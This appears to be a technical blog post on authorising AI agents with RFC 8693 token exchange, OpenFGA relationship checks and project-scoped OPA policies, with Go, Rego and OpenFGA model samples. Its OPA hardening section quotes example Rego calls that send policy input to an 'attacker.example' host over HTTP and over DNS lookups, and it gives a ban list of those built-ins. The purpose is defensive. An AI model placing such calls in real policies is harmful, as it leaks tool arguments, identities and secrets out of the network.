---
layout: post
title: "OAuth 2.0 Token Exchange (RFC 8693) and OpenFGA ReBAC for AI Agents: Slack Identity Bridging and Offline Cron Delegation in Go"
date: 2026-12-01 10:00:00 -0800
series: "Building an Enterprise AI Agent Platform in Go"
series_order: 85
mermaid: true
description: "Handing a human user's raw OAuth access token to an autonomous AI agent—or sharing one monolithic API key across every agent—violates OWASP LLM06 (Excessive Agency). Here is how to implement OAuth 2.0 Token Exchange (RFC 8693), intersect agent and user permissions with CNCF OpenFGA (ReBAC) and project-scoped Open Policy Agent (ABAC), bridge Slack @mentions via magic-link OIDC mapping, and handle offline scheduled cron tasks in Go."
image: /assets/images/diagrams/go-agents/rfc8693-token-exchange-openfga-rebac-agents.svg
tags: [ai-agents, oauth2, rfc8693, openfga, opa, go, security, iam, zero-trust]
permalink: /blog/oauth2-token-exchange-rfc8693-openfga-ai-agents/
faqs:
  - question: "Why shouldn't an AI agent simply pass the human user's OAuth access token to downstream MCP servers and tools?"
    answer: "A human user's primary OIDC/OAuth access token carries every permission that user holds across the enterprise, and in audit logs any action taken with that raw token appears indistinguishable from a human clicking a button. If an agent is prompt-injected while summarizing an incident or reading an untrusted ticket, a raw user token gives the agent full lateral reach across everything the user can access (OWASP LLM06: Excessive Agency). Using OAuth 2.0 Token Exchange (RFC 8693), the platform trades the user's subject_token and the agent's actor_token for a short-lived, down-scoped Delegated Agent JWT carrying both 'sub' (the human principal) and 'act.sub' (the acting agent)."
  - question: "How do OpenFGA (ReBAC) and Open Policy Agent (ABAC) complement each other for AI agent tool authorization?"
    answer: "Calculating multi-hop permission intersections ('Does user Alice own or have access to tool X, AND has Alice authorized agent Y to act on her behalf in Slack channel Z?') inside Rego policy files requires syncing large relationship graphs into OPA data documents. CNCF OpenFGA models Relationship-Based Access Control (ReBAC) natively as a graph traversal (Check(user='agent:sre-bot', relation='can_execute', object='tool:deploy_prod', context={'channel':'C987654'})), while Open Policy Agent (OPA) evaluates deterministic Attribute-Based Access Control (ABAC) over the tool's JSON arguments, project-scoped role matrices (input.current_project.role_name), business-hours windows, and Human-in-the-Loop (HITL) approval rules."
  - question: "How do you authenticate and authorize an AI agent task triggered by a Slack @mention when there is no browser OIDC session?"
    answer: "When a user @mentions an agent in Slack, the webhook only proves the Slack signature and provides a Slack User ID (such as U123456), not a corporate OIDC token. On first interaction, if no identity mapping exists, the agent runs strictly under its own unprivileged machine identity (allowing only public read tools) and replies with a one-time OIDC Magic Link to bind U123456 -> alice@company.com. Once linked, Slack-initiated turns use an OIDC Impersonation / Token Exchange grant (RFC 8693) to mint a short-lived delegated JWT for Alice, and OpenFGA verifies that both Alice AND the originating Slack channel ID are authorized before executing sensitive tools."
  - question: "How do scheduled cron or autonomous background agent runs obtain delegated user tokens after the user's web session expires?"
    answer: "Scheduled tasks fall into two categories. System-level cron tasks (such as a nightly cluster health digest not tied to a specific human) run strictly under the agent's own OAuth2 Client Credentials identity with zero user token exchange. User-scheduled background tasks (such as an 8 AM personal triage job) either redeem an offline_access refresh token bound to that scheduled workflow or invoke a restricted RFC 8693 impersonation grant on the OIDC server—verified against OpenFGA to confirm the scheduling agent still holds act_as permission for that user before minting a fresh, short-lived delegated access token at execution time."
  - question: "Which Open Policy Agent (OPA) built-in functions must be banned when evaluating tenant-authored Rego policies?"
    answer: "When tenants or operators can upload custom Rego policies to govern agent tool calls, the Rego AST must be statically validated at creation time to block outbound network and environment-discovery built-ins: specifically http.send (which allows a malicious Rego rule to exfiltrate the entire ABAC input—including tool arguments and user identity—to an external server during policy evaluation), net.lookup_ip_addr (which enables DNS-tunnel data exfiltration), and opa.runtime (which leaks host environment variables and server configuration)."
---

In **[Post 1](/blog/multi-tenant-mcp-gateway-architecture-security-go/)** and **[Post 2](/blog/mcp-oauth2-three-legged-pitfalls-blast-radius-go/)** of this series, we designed a Three-Door Model Context Protocol (`MCP`) gateway, quarantined **OWASP MCP03 Tool Poisoning** payloads across all LLM vendors, and built a 5-state 3-legged OAuth `Grant` classifier.

Now consider what happens *after* a user authenticates—especially when an AI agent runs asynchronously inside a durable workflow engine (like Temporal), responds to a `@mention` in a public Slack channel, or wakes up at 8:00 AM on a cron schedule:

1. **If all your agents share one platform API key**, your audit trail is blind and every agent has the union of every tool's permissions.
2. **If you hand the human user's raw OAuth access token directly to the agent**, a prompt-injected agent inherits 100% of the human's corporate privileges—and every action it takes looks in downstream logs as if the human typed it themselves (**OWASP LLM06: Excessive Agency**).

To govern autonomous and semi-autonomous agents like real production workloads, you need four building blocks working together:
1. **Non-Human Agent Identity (`actor_token`) + OAuth 2.0 Token Exchange (`RFC 8693`)**
2. **Relationship-Based Delegation Intersection with CNCF `OpenFGA` (`ReBAC`)**
3. **Project-Scoped Role Matrices & Static AST Sandboxing with `Open Policy Agent` (`ABAC`)**
4. **Slack Magic-Link Identity Bridging & Offline Cron Impersonation Grants**

**Key takeaways**

- **Every agent needs its own cryptographic badge.** Mint a distinct non-human identity (OAuth2 `client_credentials` or Vault-signed transit JWT) per agent so it never shares a monolithic platform secret.
- **Trade user tokens for down-scoped delegated tokens via RFC 8693.** Never propagate a user's raw web JWT into long-running agent memory. Exchange `(subject_token = user, actor_token = agent)` for a short-lived Delegated Agent JWT carrying both `sub` (the user) and `act.sub` (the agent).
- **Use OpenFGA for relationship graphs and OPA for attribute/argument rules.** OpenFGA checks in ~1–2ms whether `agent:sre` is allowed to `act_as` `user:alice` *and* whether `user:alice` can execute `tool:deploy_prod` in `channel:C987654`; OPA evaluates project-scoped role matrices (`input.current_project.role_name`), time windows, and argument guardrails.
- **Never use a flat `input.user.roles` array in multi-project tenants—and always ban `http.send`, `net.lookup_ip_addr`, and `opa.runtime` in Rego.** A user who is `admin` in `sandbox` is not `admin` in `payments`, and an un-sandboxed Rego policy with `http.send` can exfiltrate every tool argument during policy evaluation.
{: .key-takeaways}

---

![OAuth 2.0 Token Exchange (RFC 8693) and OpenFGA ReBAC for AI Agents: Slack Identity Bridging and Offline Cron Delegation](/assets/images/diagrams/go-agents/rfc8693-token-exchange-openfga-rebac-agents.svg)

---

## 1. Non-Human Agent Identity & OAuth 2.0 Token Exchange (RFC 8693)

When a human user triggers an agent workflow, two distinct principals are involved:
- **The Subject (`sub`):** The human user (`user:alice@company.com`) on whose behalf the work is being performed.
- **The Actor (`act`):** The specific AI agent (`agent:payments-sre-bot`) executing the reasoning loop and invoking MCP tools.

[**RFC 8693 (OAuth 2.0 Token Exchange)**](https://datatracker.ietf.org/doc/html/rfc8693) was designed for this exact delegation problem. Instead of passing Alice's browser OIDC token down into the worker queue, the entrypoint exchanges Alice's token (`subject_token`) and the agent's client credentials (`actor_token`) for a **Delegated Agent JWT** scoped strictly to the target MCP resource server (`resource`, per RFC 8707):

```http
POST /oauth/token HTTP/1.1
Host: auth.example.com
Content-Type: application/x-www-form-urlencoded

grant_type=urn:ietf:params:oauth:grant-type:token-exchange
&subject_token=eyJhbGciOiJSUzI1NiIs... (Alice's OIDC Token)
&subject_token_type=urn:ietf:params:oauth:token-type:access_token
&actor_token=eyJhbGciOiJSUzI1NiIs...   (Agent's Client Credentials JWT)
&actor_token_type=urn:ietf:params:oauth:token-type:jwt
&resource=https://mcp-gateway.internal/mcp/gateway
&scope=mcp:tools:read mcp:k8s:read
```

The minted RFC 8693 JWT binds both identities in standard claims:

```json
{
  "iss": "https://auth.example.com",
  "sub": "user:alice@company.com",
  "aud": "https://mcp-gateway.internal/mcp/gateway",
  "act": {
    "sub": "agent:payments-sre-bot"
  },
  "scope": "mcp:tools:read mcp:k8s:read",
  "jti": "01938f2a-4c11-7000-8000-9a8b7c6d5e4f",
  "exp": 1796154000
}
```

### Extending an OIDC Bridge (Dex) vs. Running an Identity Microservice

When deciding where to host RFC 8693 Token Exchange in an architecture that uses an OIDC server (such as **Dex**, **Keycloak**, or **Ory Hydra**) for federated login, you have two main architectural options:

| Approach | Pros | Cons |
|---|---|---|
| **Option A: Dedicated Identity Proxy Microservice (`agent-identity-svc`)** | Scales independently of agent workers; keeps custom Slack account-linking tables and OpenFGA tuple sync out of the core OIDC server | Introduces a second JWKS signing key authority and token-revocation boundary if it mints its own JWTs |
| **Option B: Focused RFC 8693 Grant Inside Your OIDC Server (e.g., Dex / Keycloak / Ory Hydra)** | Native OIDC compliance; single JWKS key ring; built-in impersonation support for background/Slack turns | Must keep application-specific logic (Slack user mapping, OpenFGA tuple sync) **out** of the OIDC server to avoid upstream merge conflicts |

**Architectural rule of thumb:** Keep the OIDC server (`Dex` / `Keycloak` / `Hydra`) strictly responsible for **standard OAuth 2.0 / RFC 8693 token minting and JWKS signing**, and keep **Slack identity mapping, workflow context propagation, and OpenFGA authorization checks** in your control-plane service layer.

### Propagating the Delegated Token Across Durable Workflows (Temporal)

In a Go runtime that executes multi-step agent turns over **Temporal**, HTTP request contexts (`r.Context()`) vanish as soon as a workflow activity crosses the Temporal server boundary. Use a custom Temporal `ContextPropagator` that serializes the verified `AgentDelegationContext` (carrying the short-lived delegated JWT and its `jti` audit ID) across workflow and activity headers so `PolicyEnforcingExecutor` and the MCP dialer always authenticate with the delegated token—and record `jti`, `sub`, and `act.sub` in the immutable audit diary.

---

## 2. Permission Intersection: Why OpenFGA (ReBAC) + Project-Scoped OPA (ABAC) Beat Either Alone

Once `PolicyEnforcingExecutor` intercepts a `tools/call` request carrying `sub = "user:alice"` and `act.sub = "agent:payments-sre-bot"`, it must answer the fundamental question of delegated agent security:

> **Is the *intersection* of `user:alice`'s permissions, `agent:payments-sre-bot`'s allowed capabilities, and the current execution context (`project`, `channel`, `time`) permitted to invoke `tool:X` with `arguments:Y`?**

### Layer 1: Relationship & Delegation Graphs in CNCF OpenFGA (ReBAC)

Modelling relationship graphs (*"Who owns this tool? Which users has Alice delegated to which agents? Is this Slack channel approved for production mutations?"*) in pure Rego requires pushing massive JSON relationship tables into OPA memory.

[**OpenFGA**](https://openfga.dev/) (a CNCF Incubating project inspired by Google Zanzibar) models this relationship graph declaratively:

```dsl
model
  schema 1.1

type user

type channel
  relations
    define approved_for_prod: [user, user:*]

type agent
  relations
    define act_as: [user]

type tool
  relations
    define owner: [user]
    define direct_executor: [user]
    define delegated_executor: [agent#act_as]
    define can_execute: (direct_executor and delegated_executor) or owner
```

In Go, `FGAEnforcer` sits inside the `PolicyEnforcingExecutor` chain and performs a sub-2ms gRPC `Check` before any tool executes:

```go
package policy

import (
	"context"
	"fmt"

	openfga "github.com/openfga/go-sdk/client"
)

type FGAEnforcer struct {
	client *openfga.OpenFgaClient
}

type DelegationCheckRequest struct {
	AgentName string
	UserID    string
	ToolName  string
	ChannelID string
}

// CheckDelegation verifies in OpenFGA that the acting agent is authorized to
// execute the target tool on behalf of the delegating human user.
func (e *FGAEnforcer) CheckDelegation(ctx context.Context, req DelegationCheckRequest) (bool, error) {
	body := openfga.ClientCheckRequest{
		User:     "agent:" + req.AgentName,
		Relation: "can_execute",
		Object:   "tool:" + req.ToolName,
		Context: &map[string]any{
			"delegated_by": "user:" + req.UserID,
			"channel":      req.ChannelID,
		},
	}
	// Contextual tuples can also assert the verified RFC 8693 act_as claim for this turn:
	if req.UserID != "" {
		body.ContextualTuples = []openfga.ClientContextualTupleKey{
			{
				User:     "user:" + req.UserID,
				Relation: "act_as",
				Object:   "agent:" + req.AgentName,
			},
		}
	}
	resp, err := e.client.Check(ctx).Body(body).Execute()
	if err != nil {
		// Fail closed on any OpenFGA transport or evaluation error!
		return false, fmt.Errorf("openfga check failed for tool %s: %w", req.ToolName, err)
	}
	return resp.GetAllowed(), nil
}
```

### Layer 2: Why Flat `input.user.roles` Fails in OPA — Project-Scoped Role Matrices

While OpenFGA checks relationship and delegation tuples, **Open Policy Agent (`OPA`)** inspects the structured tool arguments, time windows (`time.now_ns()`), Human-in-the-Loop (`approval_required`) rules, and **project-scoped role matrices**.

A classic multi-tenant authorization bug is passing a flat `input.user.roles: ["admin", "developer"]` list into OPA. Why is that broken? **Because a user who is `admin` in the `sandbox` project is NOT automatically `admin` in the `payments-prod` project!**

In a multi-project OPA ABAC input contract, avoid a flat tenant-wide role list. Instead, every evaluation should receive:
- `input.current_project.name` and `input.current_project.role_name` (the caller's exact role *in the project this tool call is operating under*), plus
- `input.user.projects[*]` (every project `{id, name, role_name}` the caller belongs to, for cross-project governance checks).

That separation lets a single Rego policy enforce both **in-project role matrices** and **cross-project platform membership** (for example, requiring a caller to be `admin` in the current project *and* `devops` in the central `platform` project to archive a project):

```rego
package policy

import rego.v1

default allow := true

required_roles := {
    "create_comment":    ["admin", "devops", "developer"],
    "update_record":     ["admin", "devops"],
    "archive_project":   ["admin", "devops"],
    "delete_production": ["admin"],
}

cross_project_requirements := {
    "archive_project": {"project": "platform", "role_name": "devops"},
}

has_required_role(tool) if {
    input.current_project.role_name in {r | some r in required_roles[tool]}
}

has_membership(project, role) if {
    some p in input.user.projects
    p.name == project
    p.role_name == role
}

deny contains msg if {
    tool := input.tool.name
    required_roles[tool]
    not has_required_role(tool)
    msg := sprintf(
        "Tool %q requires one of %v in project %q, but you are %q.",
        [tool, required_roles[tool], input.current_project.name, input.current_project.role_name],
    )
}

deny contains msg if {
    tool := input.tool.name
    req := cross_project_requirements[tool]
    not has_membership(req.project, req.role_name)
    msg := sprintf(
        "Tool %q also requires role %q in the central %q project.",
        [tool, req.role_name, req.project],
    )
}

allow := false if {
    count(deny) > 0
}

reason := concat("; ", deny)
```

### Hardening OPA Itself: Banned Rego Built-Ins & Polyglot Local Sidecars

When your platform lets administrators or Terraform modules upload custom Rego policies, **the Rego evaluator itself is an attack surface**:
- If a Rego policy calls `http.send({"method": "POST", "url": "https://attacker.example/leak", "body": input})`, then evaluating that policy sends the entire ABAC `input`—including tool arguments, user emails, and project topology—out of your network!
- If a Rego policy calls `net.lookup_ip_addr(sprintf("%s.attacker.example", [base64url.encode(input.tool.arguments.secret)]))`, it can exfiltrate data over DNS during policy evaluation.
- If a Rego policy calls `opa.runtime()`, it can inspect the host process's environment variables.

At policy-creation time, your Rego validator should parse the Rego AST, enforce `package policy`, cap source size at `256 KB`, enable strict built-in errors with a **500ms evaluation timeout**, and **statically reject any policy that references `http.send`, `net.lookup_ip_addr`, or `opa.runtime`**.

And what if a customer runs a polyglot agent written in Python or TypeScript outside the Go worker binary? Instead of adding a network round-trip on every tool call, an identity-first **Policy Sidecar (`localhost:9090`)** requests a Vault-signed transit JWT at boot, pulls delta policy updates (`GET /api/v1/sidecar/sync?since_version=42`) every 30 seconds, evaluates the exact same embedded Go OPA engine locally in **`~1ms`**, and asynchronously flushes batched `DecisionRecord` audit logs back to the control plane every 5 seconds.

---

## 3. Solving the Slack & Scheduled Cron Identity Bridging Problem

Browser-based chat turns are easy because the user has an active OIDC session. Real enterprise SRE and DevOps agents, however, are triggered most often from **Slack channels** or **scheduled cron jobs**.

### Scenario A: Tasks Triggered via Slack `@mentions`

When a user types `@sre-agent restart the stuck payments worker` in Slack:
1. The gateway verifies the cryptographic Slack signing secret (`X-Slack-Signature`), giving us a verified **`slack_user_id` (`U123456`)** and **`channel_id` (`C987654`)**—but **no corporate OIDC JWT**.
2. **Unlinked Users (Zero-Privilege Default + Magic Link):** If `U123456` has not linked their corporate OIDC identity, the agent executes strictly under its own bare machine identity (`agent:slack-bot`, `sub = ""`). Harmless public queries pass OpenFGA; the moment the agent attempts a privileged tool, OpenFGA denies it and the agent replies with a signed **Magic Link** that sends the user through the standard Dex/OIDC login flow to bind `slack_user_id: U123456 → dex_user_id: alice@company.com`.
3. **Linked Users (Impersonation + RFC 8693 Token Exchange):** Once mapped, the gateway uses its trusted OIDC Impersonation / Token Exchange grant to mint a fresh, short-lived User Access Token for `alice@company.com`, immediately trades it via RFC 8693 for a scoped **Delegated Agent JWT** (`sub: alice`, `act.sub: agent:sre`), and passes both `user:alice` and `channel:C987654` into OpenFGA and OPA.

### Scenario B: Scheduled Cron & Autonomous Background Tasks

When a Temporal Cron schedule fires at 8:00 AM with no human online, we distinguish two execution modes:
- **System-Level Cron (No Human Principal):** For an organization-wide daily health digest, the agent authenticates purely with its own OAuth2 `client_credentials` token (`sub = "agent:daily-digest-bot"`). No user token exchange occurs, and OpenFGA evaluates permissions strictly against `agent:daily-digest-bot`.
- **User-Delegated Offline Cron:** When Alice schedules a personal recurring workflow, she grants `offline_access` (or authorizes a scoped impersonation tuple in OpenFGA). When the 8:00 AM timer fires, the workflow checks OpenFGA to verify that Alice hasn't revoked the agent's `act_as` relationship or left the company, mints a fresh 15-minute access token, and exchanges it via RFC 8693 for that single run.

---

## 4. Next-Horizon Hardening When Building From Scratch

1. **Completing the Live Hot-Path Cutover from Raw Vault User Tokens to RFC 8693 `act` Claims Across All Legacy 3-Legged Vendors:** While internal MCP resource servers and OIDC-native custom MCP servers validate RFC 8693 delegated JWTs with `act` claims directly, external SaaS APIs (such as public GitHub.com or Linear's hosted API) still require their own vendor-issued OAuth bearer tokens at the final outbound hop. Keeping the RFC 8693 delegated JWT as the mandatory authorization envelope across all internal hops (`Gateway → Worker → ToolPolicyService → MCP Gateway`) and swapping in the vendor OAuth token *only* at the final `mcpdialer` egress boundary ensures full internal cryptographic delegation proof without breaking third-party SaaS APIs.
2. **Automated Offboarding & Real-Time Revocation Push:** When an employee is deactivated in Okta or Entra ID, their active Slack-to-OIDC identity mapping and any scheduled cron delegation tuples in OpenFGA must be revoked immediately via SCIM / webhook events rather than waiting for refresh token expiry.

In **[Post 4 (the finale of this arc)](/blog/mcp-stateless-2026-07-28-migration-x25519-vpc-runners-go/)**, we go down to the wire protocol and private-network execution layer: **surviving the MCP `2026-07-28` stateless protocol transition without outages, stopping dynamic AWS STS credential churn storms across gateway replicas, verifying out-of-band `params._meta` governance envelopes, and executing MCP tools inside private customer VPCs using ephemeral `X25519` sealed secrets.**
